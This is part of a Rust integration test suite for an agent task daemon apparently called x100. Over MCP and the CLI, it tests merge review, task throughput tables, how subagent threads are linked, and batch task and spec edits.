    call(
        &mcp,
        "change_setting",
        json!({ "change": { "merge_review": true } }),
    )
    .await;
    // The script's leads wait on merges that a check holds, as the review test's do.
    call(
        &mcp,
        "change_setting",
        json!({ "change": { "check": {
            "command": "echo 'test result: ok. 1 passed'",
            "dir": "",
            "limit": { "secs": 600, "nanos": 0 },
            "network": false,
        } } }),
    )
    .await;
    call(&mcp, "send", json!({ "message": "Go ahead" })).await;
    let waiting = wait_for(&mcp, "inbox", "Merge to review").await;
    let task = id_in(&waiting, "verdict=approve", "tsk_");
    call(
        &mcp,
        "comment",
        json!({ "on": task, "body": "Name the farm in full.", "file": "site.html", "line": 9 }),
    )
    .await;
    wait_for(&mcp, "event", "Agreed: I will name the farm in full.").await;

    // Hour 1: sent back, the worker's task is reported and accepted again and lands once
    // approved; Tech's and the builder's tasks, which have nothing more to land, are then done.
    client
        .request(x100_proto::SetClock { at: hour(1) })
        .await
        .unwrap();
    call(
        &mcp,
        "review_merge",
        json!({ "task": task, "verdict": "send_back", "note": "See my comment." }),
    )
    .await;
    let deadline = Instant::now() + 2 * WAIT;
    let mut seen = call(&mcp, "wait", json!({ "timeout_secs": 1 })).await;
    loop {
        let (diff, refused) = try_call(&mcp, "merge_diff", json!({ "task": task })).await;
        let read = call(&mcp, "task", json!({ "task": task })).await;
        if !refused
            && diff.contains("<h1>Fernleaf Farms</h1>")
            && read.contains("Merge: Waits for your review")
        {
            break;
        }
        assert!(Instant::now() < deadline, "no new merge to review:\n{read}");
        seen = call(
            &mcp,
            "wait",
            json!({ "after": after(&seen), "timeout_secs": 10 }),
        )
        .await;
    }
    call(
        &mcp,
        "review_merge",
        json!({ "task": task, "verdict": "approve" }),
    )
    .await;
    let done = |p: &x100_core::fold::ProjectState, t| {
        p.task(t)
            .is_some_and(|r| matches!(r.state, x100_core::task::TaskState::Done(..)))
    };
    // The worker's, Tech's and the builder's tasks: all but the discarded spare one.
    client
        .wait_for(2 * WAIT, |s| {
            let p = s.projects.get(&id)?;
            let ids: Vec<_> = p
                .tasks()
                .filter(|t| !matches!(t.state, x100_core::task::TaskState::Cancelled(..)))
                .map(|t| t.task.id)
                .collect();
            (ids.len() == 3 && ids.iter().all(|t| done(p, *t))).then_some(())
        })
        .await
        .expect("the three tasks land");

    // A day after the start: a reflection opens and closes.
    client
        .request(x100_proto::SetClock { at: hour(24) })
        .await
        .unwrap();
    let reflection = client
        .request(x100_proto::Reflect { project: id })
        .await
        .unwrap()
        .task;
    client
        .wait_for(2 * WAIT, |s| {
            done(s.projects.get(&id)?, reflection).then_some(())
        })
        .await
        .expect("the reflection closes");

    // The daemon's answer, by the hour.
    let p = client.project(id).unwrap();
    let titles: Vec<_> = p.tasks().map(|t| t.task.title.clone()).collect();
    assert_eq!(titles.len(), 5, "{titles:?}");
    let by_hour = client
        .request(x100_proto::TaskThroughput {
            project: id,
            range: Range {
                bucket: Bucket::Hour,
                from: Some(hour(0)),
                to: Some(hour(25)),
            },
            filter: Default::default(),
        })
        .await
        .unwrap();
    let row = |start, c: [u32; 5]| Row {
        start,
        opened: c[0],
        done: c[1],
        cancelled: c[2],
        reflections_closed: c[3],
        open_at_end: c[4],
    };
    let mut expected: Vec<Row> = (0..25).map(|n| row(hour(n), [0; 5])).collect();
    expected[0] = row(hour(0), [4, 0, 1, 0, 3]);
    expected[1] = row(hour(1), [0, 3, 0, 0, 0]);
    expected[24] = row(hour(24), [1, 0, 0, 1, 0]);
    assert_eq!(by_hour.rows, expected, "{titles:?}");
    let totals = Totals {
        opened: 5,
        done: 3,
        cancelled: 1,
        reflections_closed: 1,
        open_at_start: 0,
        open_at_end: 0,
    };
    assert_eq!(by_hour.totals, totals);

    // By the day, the default: the project's whole life.
    let by_day = client
        .request(x100_proto::TaskThroughput {
            project: id,
            range: Range::default(),
            filter: Default::default(),
        })
        .await
        .unwrap();
    let day = |n: u64| Timestamp::from_millis(START - START % 86_400_000 + n * 86_400_000);
    assert_eq!(
        by_day.rows,
        [row(day(0), [4, 3, 1, 0, 0]), row(day(1), [1, 0, 0, 1, 0])]
    );
    assert_eq!(by_day.totals, totals);

    // Over MCP, the same numbers.
    let table = call(&mcp, "task_throughput", json!({ "project": project })).await;
    let (d0, d1) = (label(Bucket::Day, day(0)), label(Bucket::Day, day(1)));
    assert!(
        table.ends_with(&format!(
            "| {d0} | 4 | 3 | 1 | 0 | 0 |\n| {d1} | 1 | 0 | 0 | 1 | 0 |\n| total | 5 | 3 | 1 | 1 | 0 |"
        )),
        "{table}"
    );
    let hours = call(
        &mcp,
        "task_throughput",
        json!({
            "bucket": "hour",
            "from": label(Bucket::Hour, hour(0)),
            "to": label(Bucket::Hour, hour(1)),
        }),
    )
    .await;
    let (h0, h1) = (label(Bucket::Hour, hour(0)), label(Bucket::Hour, hour(1)));
    assert!(
        hours.ends_with(&format!(
            "| {h0} | 4 | 0 | 1 | 0 | 3 |\n| {h1} | 0 | 3 | 0 | 0 | 0 |\n| total | 4 | 3 | 1 | 0 | 0 |"
        )),
        "{hours}"
    );
    let spare = call(
        &mcp,
        "task_throughput",
        json!({ "project": project, "query": "Spare page" }),
    )
    .await;
    assert!(
        spare.ends_with(&format!(
            "| {d0} | 1 | 0 | 1 | 0 | 0 |\n| {d1} | 0 | 0 | 0 | 0 | 0 |\n| total | 1 | 0 | 1 | 0 | 0 |"
        )),
        "{spare}"
    );
    let (refused, is_error) = try_call(
        &mcp,
        "task_throughput",
        // An end names a whole day, so this one ends as day 1 starts, a day before day 2.
        json!({ "from": label(Bucket::Day, day(2)), "to": label(Bucket::Day, day(0)) }),
    )
    .await;
    assert!(
        is_error && refused.contains("before it starts"),
        "{refused}"
    );

    // In the CLI, the same numbers as records, and the daemon's answer as JSON.
    let cli = |args: &[&str]| {
        let out = Command::new(binary_of("x100", "x100-tui"))
            .arg("--socket")
            .arg(daemon.socket())
            .args(["tasks", "throughput", "--project", &project])
            .args(args)
            .env("X100_NO_KEYCHAIN", "1")
            .output()
            .expect("x100 runs");
        assert!(out.status.success(), "{out:?}");
        String::from_utf8(out.stdout).unwrap()
    };
    assert_eq!(
        cli(&[]),
        format!("{d0}\t4\t3\t1\t0\t0\n{d1}\t1\t0\t0\t1\t0\ntotal\t5\t3\t1\t1\t0\t0\n")
    );
    let json: x100_core::task_history::throughput::Throughput = serde_json::from_str(&cli(&[
        "--json",
        "--bucket",
        "hour",
        "--from",
        &h0,
        "--to",
        &label(Bucket::Hour, hour(24)),
    ]))
    .unwrap();
    assert_eq!(json, by_hour);
    // The filters are the Tasks view's: only the discarded spare page passes.
    assert_eq!(
        cli(&["--status", "cancelled"]),
        format!("{d0}\t1\t0\t1\t0\t0\n{d1}\t0\t0\t0\t0\t0\ntotal\t1\t0\t1\t0\t0\t0\n")
    );

    mcp.cancel().await.expect("the session ends");
    let _ = server.wait().await;
    drop(daemon);
}

const THREAD_SCRIPT: &str = r##"
[harness]
name = "fake-threads"

[[model]]
model = "fake-one"
context_window = 200000
cache_lifetime_secs = 604800
efforts = ["low", "medium", "high", "max"]
price = { input = 1.0, output = 5.0 }

[[turn]]
when = { start_pack_contains = "ROLE: Lead\n", input_contains = "\nShow a thread" }
steps = [
  { call = { write_spec = { spec = "brd", status = "draft", body = "Business requirements\n## Request\nShow a thread." } } },
  { call = { raise_task = { title = "Show a thread", ask = "Show a thread.", attachments = [], serves = { spec = "brd", section = "Request" } } }, save = "requested" },
  { call = { start_task = { task = "{{requested.task}}" } } },
  { call = { message = { to = "builder", body = "Ready to inspect the task.", attachments = [] } } },
  { call = { wait = { task = "{{requested.task}}", progress = { note = "Waiting for the inspection request.", done = 5 } } } },
]

[[turn]]
when = { start_pack_contains = "ROLE: Lead\n", input_contains = "\nInspect the task" }
steps = [
  { thinking = "Is a helper worth it here?", source = "t-1" },
  { run = "true" },
  { text = "Asking a helper to look.", source = "t-2" },
  { child = "run-1", start = "Explore", detail = "look around" },
  { child = "run-1", say = "The log is read in x100-store.", source = "c-1" },
  { call = { load_skill = { name = "design" } } },
  { text = "That is the turn." },
]
after_end = [
  { child = "run-1", say = "And served by x100d.", source = "c-2" },
  { child = "run-1", end = "Found where the log is read." },
]

[[turn]]
repeat = true
steps = [{ text = "noted" }]
"##;

#[tokio::test(flavor = "multi_thread")]
async fn a_run_is_read_as_a_thread_with_its_subagent_linked_and_the_task_lists_its_threads() {
    let Session {
        daemon: _daemon,
        mut server,
        mcp,
    } = session(THREAD_SCRIPT).await;
    let folder = tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).unwrap();
    let dir = folder.path().canonicalize().unwrap().display().to_string();
    let created = call(&mcp, "new_project", json!({ "kind":"local", "path": dir })).await;
    let project = id_in(&created, "Created project", "prj_");
    call(&mcp, "send", json!({ "message": "Show a thread" })).await;

    wait_for(&mcp, "inbox", "Ready to inspect the task.").await;
    call(&mcp, "send", json!({ "message": "Inspect the task" })).await;

    // The chief's turn, and the subagent that goes on after it, are done once the list says the
    // subagent ended.
    let started = Instant::now();
    let link = loop {
        let listed = call(
            &mcp,
            "thread",
            json!({"project": project, "kind":"subagent"}),
        )
        .await;
        let parsed: serde_json::Value = serde_json::from_str(&listed).unwrap();
        if let Some(hit) = parsed["passages"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["outcome"].is_string())
        {
            break hit.clone();
        }
        assert!(started.elapsed() < WAIT, "no child ended: {listed}");
        tokio::time::sleep(Duration::from_millis(100)).await;
    };
    let child = link["child"].as_str().unwrap().to_owned();
    let chief = link["reference"]["thread"].as_str().unwrap().to_owned();
    assert_eq!(link["quote"], "look around");
    assert_eq!(child, format!("{chief}/run-1"));
    let own = call(&mcp, "thread", json!({"project":project,"thread":child})).await;
    assert!(own.contains("The log is read in x100-store."), "{own}");
    assert!(own.contains("And served by x100d."), "{own}");
    assert!(!own.contains("Is a helper worth it here?"), "{own}");
    let mut after = 0;
    let mut positions = std::collections::BTreeSet::new();
    let mut text = String::new();
    loop {
        let page = call(
            &mcp,
            "thread",
            json!({"project":project,"thread":chief,"after":after,"limit":3}),
        )
        .await;
        let parsed: serde_json::Value = serde_json::from_str(&page).unwrap();
        let rows = parsed["passages"].as_array().unwrap();
        if rows.is_empty() {
            break;
        }
        for row in rows {
            after = row["reference"]["position"].as_u64().unwrap();
            assert!(positions.insert(after));
            text.push_str(row["quote"].as_str().unwrap());
        }
    }
    assert!(
        text.contains("Is a helper worth it here?") && text.contains("Asking a helper to look."),
        "{text}"
    );
    assert!(!text.contains("The log is read in x100-store."), "{text}");
    // The task lists the threads that acted for it, with the same keys.
    let tasks = call(&mcp, "tasks", json!({ "project": project })).await;
    let task = id_in(&tasks, "Show a thread", "tsk_");
    let task_text = call(&mcp, "task", json!({ "project": project, "task": task })).await;
    assert!(
        task_text.contains("Threads that acted for this task"),
        "{task_text}"
    );
    assert!(task_text.contains(&child), "{task_text}");
    assert!(task_text.contains(&chief), "{task_text}");
    // And the list narrows to a task or an agent.
    let by_task = call(&mcp, "thread", json!({ "project": project, "task": task })).await;
    assert!(by_task.contains(&chief), "{by_task}");
    let missing = call(
        &mcp,
        "thread",
        json!({"project":project,"thread":"unknown"}),
    )
    .await;
    assert_eq!(
        serde_json::from_str::<serde_json::Value>(&missing).unwrap()["passages"],
        json!([])
    );
    let _ = server.kill().await;
}

#[tokio::test(flavor = "multi_thread")]
async fn builder_edits_a_paused_project_in_batches() {
    let Session {
        mcp,
        mut server,
        daemon: _daemon,
    } = session(SCRIPT).await;
    let dir = tempfile::tempdir_in(env!("CARGO_TARGET_TMPDIR")).unwrap();
    std::fs::write(dir.path().join("README.md"), "Evidence").unwrap();
    let created = call(
        &mcp,
        "new_project",
        json!({"kind":"local","path":dir.path()}),
    )
    .await;
    let project = id_in(&created, "Created project", "prj_");
    call(&mcp, "pause", json!({"project":project})).await;
    let batch = json!({"items":[{"title":"Manual edit","request_id":"manual","assignee":"builder"},{"request_id":"bad","title":""},{"title":"Open issue","request_id":"next"}]});
    let create = call(&mcp, "create_task", batch.clone()).await;
    let rows: Value = serde_json::from_str(&create).unwrap();
    assert_eq!(rows[1]["code"], "rejected");
    assert_eq!(rows[2]["number"], 2);
    let task = rows[0]["task"].as_str().unwrap();
    let other = rows[2]["task"].as_str().unwrap();
    let revision = rows[0]["revision"].as_u64().unwrap();
    let retry: Value = serde_json::from_str(&call(&mcp, "create_task", batch).await).unwrap();
    assert_eq!(rows, retry);
    let doc = call(&mcp, "create_spec_document", json!({"title":"Work"})).await;
    let document = doc.split_whitespace().next().unwrap();
    let doc_read = call(&mcp, "spec", json!({"id":document})).await;
    assert!(
        doc_read.contains("Work") && doc_read.contains("revision 1"),
        "{doc_read}"
    );
    let spec = call(
        &mcp,
        "create_spec",
        json!({"document":document,"title":"Offline edits","text":"Work offline."}),
    )
    .await;
    let spec = spec.split_whitespace().next().unwrap();
    let (first, second) = tokio::join!(
        call(
            &mcp,
            "update_task",
            json!({"items":[{"task":task,"title":"Manual release","parent":other}]})
        ),
        call(
            &mcp,
            "update_task",
            json!({"items":[{"task":task,"ask":"Ship it","priority":"urgent","size":4,"link_specs":[spec]}]})
        )
    );
    for reply in [first, second] {
        let row: Value = serde_json::from_str(&reply).unwrap();
        assert_eq!(row[0]["task"], task, "{row}");
    }
    let stale = call(
        &mcp,
        "update_task",
        json!({"items":[{"task":task,"title":"stale","if_revision":revision}]}),
    )
    .await;
    assert!(stale.contains("current revision"), "{stale}");
    call(
        &mcp,
        "update_spec",
        json!({"spec":spec,"text":"Retired requirement","status":"withdrawn","if_revision":1}),
    )
    .await;
    let view = call(&mcp, "spec", json!({"id":spec})).await;
    assert!(
        view.contains("Withdrawn")
            && view.contains("revision 2 by builder")
            && view.contains("Retired requirement"),
        "{view}"
    );
    let list = call(&mcp, "tasks", json!({})).await;
    assert!(
        list.lines()
            .any(|l| l.starts_with("  T-") && l.contains("Manual release") && l.contains("S4")),
        "{list}"
    );
    let view = call(&mcp, "task", json!({"task":task})).await;
    assert!(
        view.contains("Ship it")
            && view.contains("Offline edits")
            && view.contains("Assignee: builder"),
        "{view}"
    );
    assert!(list.contains("assigned to builder"), "{list}");
    assert!(
        !call(&mcp, "spec", json!({"id":spec}))
            .await
            .contains("·  ·")
    );
    let generated = call(
        &mcp,
        "create_task",
        json!({"title":"Fresh","request_id":null}),
    )
    .await;
    assert!(generated.contains("tsk_"), "{generated}");
    let found = call(&mcp, "tasks", json!({"assignee":["builder"]})).await;
    assert!(
        found.contains("Manual release") && !found.contains("Fresh"),
        "{found}"
    );
    let git = |args: &[&str]| {
        let output = std::process::Command::new("git")
            .arg("-C")
            .arg(dir.path())
            .args(args)
            .output()
            .unwrap();
        assert!(
            output.status.success(),
            "git {args:?}: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        String::from_utf8(output.stdout).unwrap().trim().to_owned()
    };
    git(&["branch", "-m", "master"]);
    let main = git(&["rev-parse", "refs/heads/master"]);
    git(&["switch", "-c", "unmerged"]);
    git(&[
        "-c",
        "user.name=Builder",
        "-c",
        "user.email=builder@example.invalid",
        "commit",
        "--allow-empty",
        "-m",
        "outside main",
    ]);
    let side = git(&["rev-parse", "HEAD"]);
    git(&["switch", "master"]);
    let results:Value=serde_json::from_str(&call(&mcp,"update_task",json!({"items":[{"task":task,"state":"done","sha":side},{"task":task,"state":"done","sha":main},{"task":other,"state":"discard","reason":"same work","survivor":task}]})).await).unwrap();
    assert_eq!(results[0]["code"], "rejected");
    assert_eq!(results[1]["task"], task);
    assert_eq!(results[2]["task"], other);
    let reopened=call(&mcp,"update_task",json!({"items":[{"task":task,"state":"reopen","priority":"urgent","size":3,"unlink_specs":[spec]},{"task":task,"state":"cancel","reason":"Stopped by builder"}]})).await;
    assert!(!reopened.contains("reason"), "{reopened}");
    mcp.cancel().await.unwrap();
    server.wait().await.unwrap();
}
